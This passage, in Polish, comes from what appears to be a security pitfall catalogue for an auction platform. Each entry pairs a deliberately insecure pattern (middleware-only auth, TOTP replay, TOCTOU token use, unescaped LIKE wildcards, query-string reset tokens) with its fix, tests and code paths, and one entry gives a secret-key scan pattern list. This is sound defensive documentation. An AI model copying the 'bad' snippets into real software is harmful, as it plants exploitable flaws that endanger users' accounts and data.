`upload-slot.interceptor.ts` (2 uploady naraz, najwyżej 1 na użytkownika), `caddy/Caddyfile` (26 MB tylko dla trasy zdjęć). Testy
V31, VE24; reszta ryzyka: SD39.

### P37 - Autoryzacja tylko w middleware Next.js
**Źle:** ochrona `/admin` wyłącznie przez `middleware.ts`/`proxy.ts` Next.js. CVE-2025-29927: nagłówek
`x-middleware-subrequest` pozwalał całkowicie ominąć middleware w podatnych wersjach.
**Dobrze:** frontend tylko ukrywa ekrany; każda decyzja w backendzie (D2, D14). `proxy.ts` służy wyłącznie do CSP.
Status: ZROBIONE. **Kod:** `frontend/proxy.ts` (tylko CSP i nonce), `backend/src/common/auth/roles.guard.ts`; test VX16; `scripts/check-frontend.mjs` odrzuca `middleware.*`, Route Handlers i ciasteczka w `proxy.ts` (VX05).

### P38 - Sekret w zmiennej `NEXT_PUBLIC_*`
**Źle:** `NEXT_PUBLIC_STRIPE_SECRET_KEY`: wszystko z prefiksem `NEXT_PUBLIC_` trafia do bundla w przeglądarce.
**Dobrze:** frontend nie ma żadnych sekretów; jedyna zmienna frontu to publiczny origin (D2).
**Test:** skan buildu frontu (`.next/static`) na wzorce kluczy (`sk_test_`, `re_`, `eyJ`).
**Kod:** w repozytorium nie ma żadnej zmiennej `NEXT_PUBLIC_*`; origin storage trafia do CSP z env kontenera
(`frontend/lib/csp.ts`). Skan 2026-12-25 w kontenerze (`/app/frontend/.next/static`, wzorce `sk_test_`,
`sb_secret_`, `service_role`, `eyJhbG`): 0 plików; ręczny, nie w CI (E0b)

### P39 - Wywołanie zewnętrznego API w transakcji
**Źle:** `await tx.bid.create(...); await resend.emails.send(...);` w transakcji: wolny Resend trzyma blokadę wiersza aukcji
(wszystkie oferty czekają), a jego błąd wycofuje poprawną ofertę.
**Dobrze:** e-mail i broadcast po commicie, z obsługą błędu (D9, D22).
**Kod:** `backend/src/common/after-commit.ts`, `photos.service.ts` (upload między dwiema transakcjami, usunięcie obiektu po
commicie). Test: `photos.e2e-spec.ts` V03 (usunięcie obiektu po commicie, awaria storage → 204), VE14 w `bids.e2e-spec.ts` (awaria poczty nie cofa oferty). Oferty: `bids.service.ts`.

### P40 - Powtórzenie kodu TOTP, brak limitu prób
**Źle:** `authenticator.check(code, secret)` bez zapamiętania kroku; 6 cyfr = 1 000 000 kombinacji bez limitu.
**Dobrze:** zapamiętany `mfa_last_step`, odrzucenie kodu z tego samego lub wcześniejszego kroku; limit 5/min/IP
i licznik prób jak przy haśle (D6). Zapis kroku jednym warunkowym `UPDATE … WHERE mfa_last_step IS NULL OR
mfa_last_step < $s` z kontrolą liczby wierszy (P42); `enable` zapisuje krok kodu, którym włączono MFA, więc ten sam
kod nie zaloguje drugi raz (A2 z /plan-eng-review E2). `afterTimeStep` z `otplib` nieużywane: źródłem prawdy jest warunek w bazie. Status: ZROBIONE.
**Test:** `backend/test/mfa.e2e-spec.ts` V20 (powtórzony kod i kod z `enable` → 401), VE29, VE03 (dwa równoległe
`mfa/verify` z tym samym kodem → jeden 200, jeden 401), VE26 (złe kody liczone do blokady mimo ponownego hasła);
429: VE25 na `mfa/setup` (ten sam dekorator `limitPerMinute` 5/min/IP co `mfa/verify`; osobnego testu 429 dla `mfa/verify` brak).
**Kod:** `backend/src/auth/mfa.service.ts` (`consumeTotp`, `matchTotp`, `enable`), `backend/src/auth/auth.service.ts` (`verifyMfa`), `backend/src/auth/auth.controller.ts` (`@limit(AUTH_THROTTLE_LIMITS.mfaVerify)`)

### P41 - Czas startu transakcji zamiast czasu po blokadzie
**Źle:** `SELECT … FOR UPDATE` i porównanie `ends_at` z `now()`; `now()` to czas **rozpoczęcia** transakcji, więc
oferta, która czekała na blokadę dłużej niż do końca aukcji, przechodzi.
**Dobrze:** po uzyskaniu blokady osobny odczyt `clock_timestamp()` i warunek `ends_at > clock_timestamp()` w samym
`UPDATE` z kontrolą liczby wierszy (D9, ENG-1). Status: ZROBIONE.
**Test:** VE01 w `backend/test/bids.e2e-spec.ts`. **Kod:** `backend/src/bids/place-bid.ts` (F18); ten sam zegar w `auction-closing.service.ts` i `payment-expiry.service.ts`

### P42 - Odczyt, potem zapis przy jednorazowym sekrecie
**Źle:** `findFirst({ where: { tokenHash, usedAt: null } })`, a potem `update({ usedAt: now })`; dwa równoległe
żądania przechodzą oba sprawdzenie (TOCTOU, CWE-367).
**Dobrze:** jedno `UPDATE … SET used_at = now() WHERE id = $1 AND used_at IS NULL` i kontrola liczby wierszy; to samo
dla kroku TOTP, kodu zapasowego i licznika prób (`… RETURNING`) (ENG-3). Status: ZROBIONE.
**Test:** VE03 (`backend/test/auth.e2e-spec.ts`: refresh, token weryfikacji, token resetu; `backend/test/mfa.e2e-spec.ts`: kod TOTP i kod zapasowy w `mfa/verify` i `disable`). **Kod:** `backend/src/auth/auth.service.ts` (`verifyEmail`, `resetPassword`: `updateMany` z `usedAt: null`), `backend/src/auth/sessions.service.ts` (`refresh`), `backend/src/auth/mfa.service.ts` (`consumeTotp`: `$executeRaw` z `mfa_last_step < step`; `consumeSecondFactor`: `updateMany` z `userId`, `codeHash`, `usedAt: null`), `backend/src/auth/lockout.service.ts` (`registerFailure`: `UPDATE … RETURNING`)

### P43 - Wyjątek z wnętrza transakcji wycofuje zapis odrzucenia
**Źle:** w `$transaction` inkrementacja `failed_login_count`, a potem `throw new UnauthorizedException()`; rollback
cofa licznik, więc blokada konta nigdy nie zadziała, a zdarzenie `LOGIN_FAILED` znika.
**Dobrze:** zapisy ścieżki odrzucenia commitowane osobno przed zwróceniem błędu; transakcja biznesowa zwraca obiekt
wyniku, wyjątek HTTP powstaje po niej (D19 p.4, ENG-4). Status: ZROBIONE.
**Test:** VE04, VE25, VE26. **Kod:** `backend/src/auth/lockout.service.ts` (`LockoutService`: licznik z okna 15 min, `locked_until`, `ACCOUNT_LOCKED`; od E2 wyciągnięty z `auth.service.ts`), `backend/src/auth/auth.service.ts` (`login`, `verifyMfa`: transakcja zwraca wynik, `INVALID_CREDENTIALS` rzucane dopiero po niej), `backend/src/auth/mfa.service.ts` (step-up)

### P44 - Limit „per użytkownik” liczony przed uwierzytelnieniem
**Źle:** jeden globalny `ThrottlerGuard` przed `JwtAuthGuard` z kluczem `user?.id ?? ip`; użytkownika jeszcze nie ma,
więc limit ofert jest w praktyce per IP (wszyscy za NAT-em dzielą jeden limit, a jeden użytkownik obchodzi go
zmianą IP).
**Dobrze:** `IpThrottlerGuard` na początku i osobny `UserThrottlerGuard` po `RolesGuard` (D14, ENG-9). Status: ZROBIONE dla uploadu
(E4), oferty w E5.
**Test:** VE10. **Kod:** `backend/src/common/auth/user-throttler.guard.ts` na `POST /auctions/:id/photos`; VE24: 21. żądanie
użytkownika → 429 z innego IP

### P45 - Token jednorazowy w query stringu linku z e-maila
**Źle:** `/reset-password?token=…`; token trafia do logów dostępu proxy, historii przeglądarki i nagłówka `Referer`
(CWE-598).
**Dobrze:** token we fragmencie (`#token=…`), którego przeglądarka nie wysyła; strona czyta `location.hash`, czyści
go i wysyła `POST`em; redakcja `set-cookie` w logach (ENG-20). Status: ZROBIONE.
**Test:** V19, VX13 (`frontend/lib/url-token.test.ts`: zniekształcony token nie wychodzi do API); /qa E1. **Kod:** `backend/src/mail/mail.templates.ts` (`#token=`), `frontend/lib/url-token.ts` (`takeTokenFromHash` czyści fragment), `backend/src/common/logging/logger.options.ts`

### P46 - Promise bez obsługi po commicie
**Źle:** `this.mail.send(...)` bez `await` i bez `catch` po zatwierdzeniu oferty; odrzucony promise przy
`unhandledRejection → exit` zabija proces w końcówce aukcji.
**Dobrze:** jedyna droga pracy po commicie to `runAfterCommit(fn)`, który łapie błąd i zapisuje `WARN`; ESLint
`no-floating-promises` jako błąd (D19 p.6, ENG-22). Status: ZROBIONE.
**Test:** VE14 (`backend/src/common/after-commit.spec.ts`). **Kod:** `backend/src/common/after-commit.ts`, `eslint.config.mjs` (`no-floating-promises`)

### P47 - Reguła widoczności powielona w kilku miejscach
**Źle:** warunek „zablokowana aukcja tylko dla właściciela i admina” w szczegółach, ale nie w `GET /:id/bids`,
podpisywaniu zdjęć albo WS `join`; ukryta aukcja wycieka bocznym kanałem (CWE-639).
**Dobrze:** jedna czysta funkcja `canViewAuction` wołana przez każdą ścieżkę odczytu, z testem tabelarycznym
(D31 p.6, ENG-19). Status: ZROBIONE: szczegóły, katalog admina i podpisywanie zdjęć (E4), oferty i WS `join` (E5).
**Test:** VE13, VX07. **Kod:** `backend/src/auctions/can-view-auction.ts`; VX18, VX19 w `auctions.e2e-spec.ts`; VE13 w `bids.e2e-spec.ts` i `realtime.e2e-spec.ts`

### P48 - Klucz idempotencji liczony przy każdym wywołaniu
**Źle:** `idempotencyKey: 'checkout-' + payment.id + '-' + attempt` z licznikiem w pamięci albo `expires_at`
liczone od nowa przy ponowieniu; Stripe odrzuca ten sam klucz z innymi parametrami albo tworzy drugą sesję.
**Dobrze:** próba zapisana w `payment_checkout_sessions` przed wywołaniem; klucz `checkout-<id próby>` i parametry
z zapisanej próby; wywołanie poza transakcją (P39) (D12, ENG-8). Status: ZROBIONE.
**Test:** VE09 w `backend/test/checkout.e2e-spec.ts` i `backend/src/payments/stripe.gateway.spec.ts`. **Kod:** `backend/src/payments/checkout.service.ts` (`currentAttempt`, `store`); F21

### P49 - Pomiar czasu zdradza istnienie konta mimo identycznej odpowiedzi
**Źle:** rejestracja istniejącego e-maila kończy się od razu (bez hashowania), a nowego czeka na Argon2id i wysyłkę
maila; różnica czasu ujawnia konto (CWE-208).
**Dobrze:** Argon2id na obu ścieżkach, e-mail po odpowiedzi i dolny próg czasu odpowiedzi 300 ms (D45). Bez progu dodatkowy zapis nowego
konta dawał 44 i 31 ms, czyli 91% trafnych rozróżnień z jednej próby. Status: ZROBIONE.
**Test:** V13 (identyczna odpowiedź), V14 (próg i pomiar, `12-weryfikacja.md` §3.9). **Kod:** `backend/src/auth/auth.service.ts` (`register`: hash przed sprawdzeniem istnienia konta, e-mail przez `AfterCommit.run`)

### P50 - Domyślne strony błędów frameworka łamią ścisłe CSP
**Źle:** ścisłe `style-src` z nonce, ale strony 404 i błędu renderowania zostają domyślne; Next.js renderuje je
z inline `style`, przeglądarka blokuje style i wypisuje naruszenia CSP. Kusi wtedy dopisanie `'unsafe-inline'`,
co otwiera drogę wstrzyknięciu stylów (exfiltracja przez selektory CSS, CWE-79).
**Dobrze:** własne `not-found.tsx`, `error.tsx`, `global-error.tsx` ostylowane klasami; CSP bez zmian (D18 p.5).
Wykryte spike'iem E0a. Status: ZROBIONE.
**Test:** `/qa`: wejście na nieistniejącą trasę, konsola bez naruszeń CSP (wynik w `12-weryfikacja.md`).
**Kod:** `frontend/app/not-found.tsx`, `frontend/app/error.tsx`, `frontend/app/global-error.tsx`, `frontend/proxy.ts`

### P51 - Wylogowanie, które po wygaśnięciu access tokenu nic nie robi
**Źle:** klient nie odświeża tokenu przed `POST /auth/logout`, endpoint wymaga ważnego access tokenu, a błąd 401
jest połykany i UI pokazuje stan „wylogowany”. Po 15 min bezczynności sesja w bazie i ciasteczko refresh zostają;
następne wejście na stronę loguje użytkownika ponownie (na wspólnym komputerze przejmuje go kolejna osoba, CWE-613).
**Dobrze:** wylogowanie przechodzi tę samą ścieżkę co inne żądania: 401 → wspólny refresh → powtórzenie logout,
który unieważnia sesję po stronie serwera. Bez nowego publicznego endpointu (D3). Wykryte w `/review` E1. Status: ZROBIONE.
**Test:** VX14 (`frontend/lib/api-client.test.ts`); powtórka curl: logout bez access 401, refresh 204, logout 204, refresh po wylogowaniu 401.
**Kod:** `frontend/lib/api-client.ts` (`NO_RETRY_PATHS` bez `/auth/logout`), `backend/src/auth/auth.controller.ts` (`logout`)

### P52 - Trasa step-up jako wyrocznia hasła
**Źle:** `mfa/setup`, `enable` i `disable` sprawdzają `currentPassword`, ale błąd zwraca tylko 401. Złodziej sesji
zgaduje hasło właściciela z wielu IP bez limitu konta, choć logowanie blokuje konto po 5 próbach (CWE-307).
**Dobrze:** każde miejsce, które sprawdza hasło albo kod, podnosi ten sam licznik blokady (zapis commitowany osobno);
blokada z trasy step-up unieważnia wszystkie sesje. D6 p.9, wykryte w /plan-eng-review E2. Status: ZROBIONE.
**Test:** `backend/test/mfa.e2e-spec.ts` VE25 ×4 (5 złych haseł w `setup` → blokada i 0 aktywnych sesji, złe kody
w `enable` i `disable` liczone tak samo, 6. żądanie w minucie → 429), VE04 (poprawne hasło przy blokadzie → 401, sesja
zostaje). Blokada z `/auth/login` sesji nie rusza: `backend/test/auth.e2e-spec.ts` VE04.
**Kod:** `backend/src/auth/lockout.service.ts` (`LockoutService`: wspólny licznik dla hasła i kodu, informacja, że blokada właśnie powstała), `backend/src/auth/step-up.service.ts` (`confirmPassword`, `settle`; przy nowej blokadzie `revokeAll(…, 'lockout')`)

### P53 - Licznik prób zerowany przez pierwszy składnik
**Źle:** poprawne hasło zeruje licznik nieudanych prób, zanim użytkownik poda kod MFA. Napastnik znający hasło co 15
minut odzyskuje 5 prób kodu (~480 na dobę), więc drugi składnik da się w końcu zgadnąć (CWE-307).
**Dobrze:** dla konta z MFA licznik zeruje dopiero udane `mfa/verify`, w tej samej transakcji co sesja. D6 p.10,
wykryte w /plan-eng-review E2. Status: ZROBIONE.
**Test:** `backend/test/mfa.e2e-spec.ts` VE26 ×2 (4 złe kody, ponowne hasło, 1 zły kod → blokada; udane `mfa/verify`
zeruje licznik i okno).
**Kod:** `backend/src/auth/auth.service.ts` (`login`: gałąź `mfaEnabled` zwraca wyzwanie bez `lockout.reset`; `verifyMfa`: `lockout.reset` w tej samej transakcji co `sessions.create`)

### P54 - Sekret TOTP jawnie w bazie albo szyfrowany bez uwierzytelnienia
**Źle:** `mfa_secret = 'JBSWY3DP…'` w kolumnie tekstowej: kopia bazy albo odczyt przez SQLi daje generator kodów dla
każdego konta. Równie źle AES-CBC/CTR ze stałym IV albo bez tagu: ten sam sekret daje ten sam szyfrogram,
a podmienionego szyfrogramu nikt nie wykryje (CWE-312, CWE-329).
**Dobrze:** AES-256-GCM, losowy IV 12 B przy każdym zapisie, tag 16 B, zapis `version(1) || iv || tag || ciphertext`;
klucz 32 B z `MFA_ENCRYPTION_KEY` walidowany przy starcie (brak klucza = brak startu); zły tag albo nieznana wersja
→ wyjątek, nigdy wartość awaryjna. Sekret oczekujący (`setup`) w osobnej kolumnie, też zaszyfrowany (D6 p.2, p.6).
Model chroni przed odczytem bazy, nie przed zapisem (SD33). Status: ZROBIONE.
**Test:** `backend/src/auth/mfa.crypto.spec.ts` V21 ×3 (szyfrogram bez sekretu i inny przy każdym wywołaniu, zmieniony
bajt → błąd tagu, inny klucz i nieznana wersja → błąd); `backend/test/mfa.e2e-spec.ts` VE12 (w bazie tylko szyfrogram
sekretu oczekującego); `app-config.spec.ts` VX01 (zły klucz zatrzymuje start).
**Kod:** `backend/src/auth/mfa.crypto.ts` (`encryptSecret`, `decryptSecret`), `backend/src/auth/auth.constants.ts` (`MFA_SECRET_FORMAT_VERSION`, `MFA_IV_BYTES`, `MFA_TAG_BYTES`), `backend/src/config/app-config.ts` (`MFA_ENCRYPTION_KEY`)

### P55 - Kody zapasowe: hash bez klucza, wyszukanie bez `user_id`, odczyt przed zużyciem
**Źle:** `sha256(code)` w bazie (krótszy niż token sekret po wycieku bazy da się przeszukać offline); wyszukanie
`findFirst({ where: { codeHash } })` bez `userId` (kod jednego konta działa na innym przy kolizji albo błędzie
zapytania); `findFirst`, a potem `update({ usedAt })` (dwa równoległe żądania zużywają ten sam kod, P42); kody z
poprzedniego włączenia MFA nadal ważne.
**Dobrze:** HMAC-SHA-256 z kluczem wyprowadzonym HKDF-SHA-256 z `MFA_ENCRYPTION_KEY` (etykieta
`golabex-recovery-codes`, więc jeden sekret nie służy bezpośrednio dwóm celom); normalizacja przed HMAC (małe litery,
bez myślników i spacji, tylko alfabet base32); zużycie jednym `updateMany` z `userId`, `codeHash` i `usedAt: null`;
`enable` usuwa stare kody i zapisuje 10 nowych, pokazanych raz (D6 p.4, ENG-28). Użycie kodu przy logowaniu daje
zdarzenie `MFA_RECOVERY_CODE_USED` i e-mail z liczbą pozostałych kodów. Status: ZROBIONE.
**Test:** `backend/src/auth/mfa.crypto.spec.ts` VE28 ×3 (format i unikalność, normalizacja, klucz pochodny ≠ klucz
szyfrowania); `backend/test/mfa.e2e-spec.ts` VE28 ×3 (kod bez myślników, kod innego użytkownika i stare kody po
ponownym `enable` → 401, drugi raz ten sam kod → 401, e-mail), VE03 (równoległe użycie).
**Kod:** `backend/src/auth/mfa.crypto.ts` (`deriveRecoveryCodeKey`, `generateRecoveryCodes`, `normalizeRecoveryCode`, `recoveryCodeHash`), `backend/src/auth/mfa.service.ts` (`consumeSecondFactor`, `enable`), `backend/src/auth/auth.service.ts` (`verifyMfa`)

### P56 - Wyzwanie MFA jako przepustka bez ponownego sprawdzenia konta
**Źle:** po haśle serwer wydaje token wyzwania podpisany tym samym kluczem i z tym samym `aud` co sesja (wyzwanie
działa jako access token); albo `mfa/verify` ufa samemu wyzwaniu: konto zablokowane, z resetem MFA albo z blokadą
prób w ciągu 5 minut wyzwania i tak dostaje sesję (CWE-287, CWE-613).
**Dobrze:** wyzwanie to JWT z `aud = golabex-mfa` w osobnym ciasteczku `__Host-gx_mfa` (5 min, `HttpOnly`, `Secure`,
`SameSite=Strict`), guard sesji przyjmuje tylko `aud = golabex-api`; `verifyMfa` czyta konto z bazy i wymaga
`ACTIVE`, `mfa_enabled = true` i braku `locked_until`; sesja z `mfa = true` powstaje dopiero po kodzie (D6 p.5, p.7,
A1 z /plan-eng-review E2). Ograniczenie: wyzwanie przeżywa reset hasła w tym oknie, drugi krok nadal wymaga kodu
(SD34). Status: ZROBIONE.
**Test:** `backend/test/mfa.e2e-spec.ts` V20 (hasło → tylko ciasteczko wyzwania, bez sesji; zamiana tokenów → 401;
wyzwanie po zablokowaniu konta albo resecie MFA → 401 bez sesji), VE04 (poprawny kod przy blokadzie → 401, kod nie
zużyty).
**Kod:** `backend/src/auth/sessions.service.ts` (`issueMfaChallenge`, `verifyMfaChallenge`), `backend/src/auth/auth.cookies.ts` (`setMfaChallengeCookie`), `backend/src/auth/auth.service.ts` (`login`, `verifyMfa`), `backend/src/auth/auth.controller.ts` (`verifyMfa`)

### P57 - Klient ponawia każde 401 po odświeżeniu sesji
**Źle:** klient API po każdym 401 robi refresh i powtarza żądanie. Na trasie step-up 401 znaczy „złe hasło albo
kod”, a nie „wygasła sesja”: jedna próba użytkownika liczy się do blokady dwa razy, a powtórzone `mfa/verify` zużywa
drugą próbę kodu (CWE-307 po stronie klienta).
**Dobrze:** refresh i ponowienie tylko po kodzie `UNAUTHENTICATED`; `/auth/login`, `/auth/mfa/verify` i
`/auth/refresh` nigdy nie są ponawiane. Wylogowanie nadal przechodzi refresh (P51). Status: ZROBIONE.
**Test:** `frontend/lib/api-client.test.ts` VX15 ×2 (step-up z `INVALID_CREDENTIALS` i odrzucone `mfa/verify` bez
refreshu i ponowienia); `/qa` 2026-12-24 (C9: złe hasło w step-upie, użytkownik zostaje zalogowany).
**Kod:** `frontend/lib/api-client.ts` (`NO_RETRY_PATHS`, warunek `failure.code !== 'UNAUTHENTICATED'` w `request`)

### P58 - Administrator wyłącza własne MFA; odzyskanie ręcznym SQL
**Źle:** `disable` działa dla każdej roli: przejęta sesja admina plus jego hasło zdejmuje drugi składnik z konta,
które ma go mieć obowiązkowo. Odzyskanie po utracie telefonu przez ręczny `UPDATE users SET mfa_enabled = false`
nie zostawia zdarzenia ani e-maila i nie wylogowuje sesji. Hasło nowego admina podane jako argument CLI zostaje
w historii powłoki i w `ps`.
**Dobrze:** `disable` dla roli `ADMIN` → 403 `FORBIDDEN` przed sprawdzeniem hasła; reset tylko `create-admin
--reset-mfa --email …` z dostępem do kontenera: jedna transakcja czyści sekrety, krok i kody, unieważnia wszystkie
sesje, zapisuje `MFA_DISABLED` (`WARN`, `actor = cli`), po commicie e-mail do właściciela. Hasło admina tylko ze stdin
(ukryte w TTY, z potoku pierwsza linia). D6 p.6, p.11, D13. Status: ZROBIONE.
**Test:** `backend/test/mfa.e2e-spec.ts` VE29 (admin → 403 `FORBIDDEN`); `backend/test/admin-cli.e2e-spec.ts` VE27
(utworzenie admina z `ADMIN_CREATED`, istniejący e-mail bez zmiany roli, hasło spoza polityki, reset MFA z sesjami
i zdarzeniem, nieznany e-mail); binarka sprawdzona ręcznie 2026-12-24 (`12-weryfikacja.md` VE27).
**Kod:** `backend/src/auth/mfa.service.ts` (`disable`), `backend/src/auth/admin-accounts.service.ts` (`createAdmin`, `resetMfa`), `backend/src/cli/create-admin.ts` (`readPassword`, `--reset-mfa`), `frontend/app/account/security/page.tsx` (admin nie widzi formularza wyłączenia: tylko UX)

### P59 - Blokada konta sprawdzana przed weryfikacją, a porażka zapisywana po niej
**Źle:** `if (user.lockedUntil > now) throw …; const ok = await verify(code); if (!ok) await registerFailure(user)`.
Odczyt `locked_until` i zapis porażki to dwa osobne zapytania. Napastnik z hasłem, challenge MFA (ważny 5 min)
i wieloma adresami IP (limit 5/min jest per IP) wysyła naraz setki kodów: każde żądanie przechodzi sprawdzenie
blokady, zanim zapisze się pierwsza porażka, więc w jednym cyklu blokady zgaduje setki kodów zamiast 5 (CWE-367,
CWE-307). Ten sam wzorzec w step-upie: zapytanie z trafionym hasłem czekające w kolejce Argon2 dostaje sekret TOTP
mimo blokady i unieważnionych sesji. Druga pułapka obok: reset hasła zeruje licznik i blokadę, a licznik obejmuje
porażki MFA, więc dostęp do skrzynki ofiary pozwala odnawiać próby kodu.
**Dobrze:** `LockoutService.attempt()`: jedna transakcja z `SELECT … FOR UPDATE` na wierszu użytkownika, sprawdzenie
blokady, weryfikacja i zapis porażki. Równoległe próby na jednym koncie są szeregowane przez Postgresa, po piątej
porażce reszta widzi blokadę i nie jest oceniana. Argon2id liczony przed transakcją, więc blokada wiersza nie trwa
przez hashowanie. Reset hasła konta z MFA nie zeruje licznika ani blokady. D33. Status: ZROBIONE.
**Test:** `backend/test/auth.e2e-spec.ts` VE30 (20 równoległych złych haseł z różnych IP → dokładnie 5
`LOGIN_FAILED`, 15 `LOGIN_LOCKED`); `backend/test/mfa.e2e-spec.ts` VE30 (to samo dla 20 kodów `mfa/verify` i 20 haseł
step-up; reset hasła nie zdejmuje blokady konta z MFA; pusty kod → 400 bez liczenia).
**Kod:** `backend/src/auth/lockout.service.ts` (`attempt`, `registerFailure`), `backend/src/auth/auth.service.ts`
(`login`, `verifyMfa`, `resetPassword`), `backend/src/auth/mfa.service.ts` (`enable`, `disable`), `backend/src/auth/step-up.service.ts` (`confirmPassword`, `settle`)

### P60 - Wymuszenie MFA admina, które odcina drogę do konfiguracji MFA albo jest otwarte dla nowych tras
**Źle:** reguła „trasa z `ADMIN` w `@Roles` wymaga sesji z MFA” bez wyjątków (admin bez MFA nie dojdzie do
`/account/mfa/setup`, zakleszczenie) albo reguła tylko dla tras z `@Roles('ADMIN')` jako jedyną rolą (każda trasa
wspólna i każda nowa jest dla admina bez MFA otwarta, fail open).
**Dobrze:** reguła po roli użytkownika na każdej trasie z `@Roles`, z czterema jawnie oznaczonymi wyjątkami
(`@AllowWithoutMfa()`: `/auth/me`, `/auth/logout`, `/account/mfa/setup`, `/account/mfa/enable`); najpierw sprawdzana
rola, potem MFA. D34. Status: ZROBIONE (`backend/src/common/auth/roles.guard.ts`, `roles.decorator.ts`; testy
`backend/test/roles.e2e-spec.ts` VE31, `route-inventory.e2e-spec.ts` VX16).

### P61 - Odblokowanie konta, które omija weryfikację e-maila
**Źle:** `unblock` ustawia zawsze `status = 'ACTIVE'`. Konto zablokowane przed potwierdzeniem adresu (np. zajęcie
cudzego e-maila, D29 p.1) staje się aktywne bez kliknięcia linku.
**Dobrze:** `ACTIVE` tylko przy `email_verified_at IS NOT NULL`, w przeciwnym razie `PENDING_VERIFICATION`; warunek
w tym samym `UPDATE`. D34, `design/admin.md` §1. Status: ZROBIONE (`backend/src/auth/admin-accounts.service.ts`
`unblock`; test `backend/test/admin-users.e2e-spec.ts` VE32).

### P62 - Trasa chroniona bez `@Roles` traktowana jak „dowolny zalogowany”
**Źle:** `RolesGuard` przepuszcza trasę bez metadanych. Zapomniany dekorator na nowym kontrolerze admina daje dostęp
każdemu kupującemu.
**Dobrze:** brak `@Roles` na trasie spoza `@Public()` → 403; test metadanych porównuje role każdej trasy z kolumną
„Upr.” w `06` (VX16), więc trasa bez dekoratora nie przejdzie CI. D14, D34. Status: ZROBIONE
(`backend/src/common/auth/roles.guard.ts` `roles_missing`; `backend/test/route-inventory.e2e-spec.ts` VX16,
`roles.e2e-spec.ts` VE31).


### P63 - Walidacja długości na tekście nieprzyciętym; przycinanie tylko w formularzu
**Źle:** `@Length(5, 500) reason` na surowym ciele żądania, a `.trim()` tylko w komponencie React. Wywołanie API
z pominięciem formularza zapisuje powód z samych spacji albo nazwę użytkownika `"     "`.
**Dobrze:** `@Trim()` przed `@Length`/`@Matches` w DTO (z `transform: true` przycięcie działa przed walidacją),
w bazie tekst przycięty; hasła bez przycinania. D35. Status: ZROBIONE (`backend/src/common/http/trim.ts`,
`backend/src/common/http/admin.dto.ts`, `backend/src/auth/auth.dto.ts`,
`backend/src/breeder-applications/breeder-applications.dto.ts`; testy VX17 w `backend/test/account.e2e-spec.ts`,
`admin-users.e2e-spec.ts`, `breeder-applications.e2e-spec.ts`).

### P64 - Wyszukiwanie `contains` bez ucieczki znaków `%` i `_`
**Źle:** `where: { title: { contains: query.q, mode: 'insensitive' } }` z surowym `q`. Prisma buduje `ILIKE '%' || q || '%'`
z parametrem (to nie jest SQL injection), ale nie ucieka znaków wzorca: `q=%` zwraca cały katalog, `_` pasuje do
dowolnego znaku, a długie wzorce typu `%_%_%_…` kosztują bazę więcej niż zwykłe wyszukiwanie.
**Dobrze:** przed zapytaniem ucieczka `\`, `%` i `_` odwrotnym ukośnikiem (domyślny znak ucieczki `LIKE` w
PostgreSQL); długość `q` 1-100 w DTO. Status: ZROBIONE (`backend/src/auctions/auctions.service.ts` `likeLiteral`;
testy V33 w `backend/test/auctions.e2e-spec.ts`: `%`, `_`, `\` i ładunki SQL dają tylko tytuły z tym tekstem;
bez ucieczki padają przypadki `%` i `_`).

### P65 - Stan konta sprawdzony tylko w guardzie
**Źle:** guard czyta `status = 'ACTIVE'`, a transakcja publikacji sprawdza już tylko właściciela i `DRAFT`. Gdy admin
blokuje konto między guardem a `UPDATE`, blokada pomija szkic (przełącza tylko `ACTIVE`), a publikacja chwilę później
tworzy aktywną aukcję zablokowanego hodowcy (CWE-367, CWE-362).
**Dobrze:** `lockActiveAccount` w tej samej transakcji: `SELECT status FROM users … FOR SHARE` koliduje z `UPDATE users`
w blokadzie konta, więc jedna z operacji czeka na drugą i widzi jej wynik. D31 p.7, kolejność blokad D9.
Status: ZROBIONE (`backend/src/common/auth/lock-active-account.ts`, używane w `auctions.service.ts` `publish` i `place-bid.ts`; test
`backend/test/auction-lists.e2e-spec.ts` VE32: publikacja wysłana w trakcie otwartej transakcji blokady → 401, szkic
bez zmian; przed poprawką aukcja była `ACTIVE`).

### P66 - `@IsOptional` przepuszcza `null` do kolumny `NOT NULL`
**Źle:** `@IsOptional()` pomija wszystkie walidatory także dla `null`; `PATCH {"title": null}` dochodził do bazy
i kończył się 500 zamiast 400 (CWE-20, A10).
**Dobrze:** pole edycji można pominąć, ale nie wyzerować: `ValidateIf((_, value) => value !== undefined)`. Parametry
zapytania zostają przy `@IsOptional`, bo z URL `null` nie przyjdzie.
Status: ZROBIONE (`backend/src/auctions/auctions.dto.ts` `IfPresent`; test `backend/test/auctions.e2e-spec.ts` VX07 ×2).

### P67 - Globalny limit współbieżności bez limitu na użytkownika
**Źle:** semafor „2 uploady naraz” dla całego procesu, zajmowany przed odczytem ciała. Jeden hodowca otwiera dwa
żądania, wysyła dane po bajcie i zajmuje oba miejsca: zdjęć nie doda nikt inny (CWE-400, CWE-770). Limit
20 żądań na godzinę tego nie zatrzymuje, bo wystarczą dwa.
**Dobrze:** interceptor pamięta, kto zajmuje miejsce, i odmawia drugiego temu samemu użytkownikowi (503
`SERVICE_BUSY`); miejsce zwalnia `finalize`, także po błędzie i zerwaniu. D11 p.3, wykryte w /cso E4; reszta ryzyka
(dwa konta w zmowie): SD39.
Status: ZROBIONE (`backend/src/auctions/upload-slot.interceptor.ts`; VE24 w `upload-slot.interceptor.spec.ts`
i `photos.e2e-spec.ts`).

### P68 - Stan płatności w polu `status`, ukryty tylko przez frontend
**Źle:** API zwraca każdemu `status: "UNPAID"` albo `"PAID"`, a ekran zamienia to na „Ended”. Gość czyta w odpowiedzi REST,
że zwycięzca nie zapłacił (CWE-200, CWE-602). Stary test wręcz potwierdzał ten wyciek.
**Dobrze:** serwer zamienia trzy stany płatności na `ENDED` (`publicStatus`), a prawdziwy status dostaje tylko sprzedawca,
zwycięzca i admin po MFA (`visibleStatus`). Lista publiczna i zdarzenia WebSocket są publiczne domyślnie, widoki własne i admina
dodają prawdziwy status jawnie. D39, wykryte w /review E5.
Status: ZROBIONE (`backend/src/auctions/can-view-auction.ts`, `auctions.view.ts`, `bids.view.ts`; VX08 w `can-view-auction.spec.ts`,
`auctions.e2e-spec.ts`, `bids.e2e-spec.ts`).

### P69 - Licznik limitu trzymany w połączeniu WebSocket
**Źle:** `socket.data.joins += 1` i odmowa po 30. `join`. Klient rozłącza się, łączy ponownie i liczy od zera, a każdy `join`
to zapytanie do bazy bez logowania (CWE-770). Limit 20 połączeń na IP dotyczy tylko połączeń otwartych naraz.
**Dobrze:** licznik per IP w `ThrottlerStorage`, tym samym co limity REST: 100 `join` na minutę niezależnie od liczby
połączeń. D10, wykryte w /cso E5.
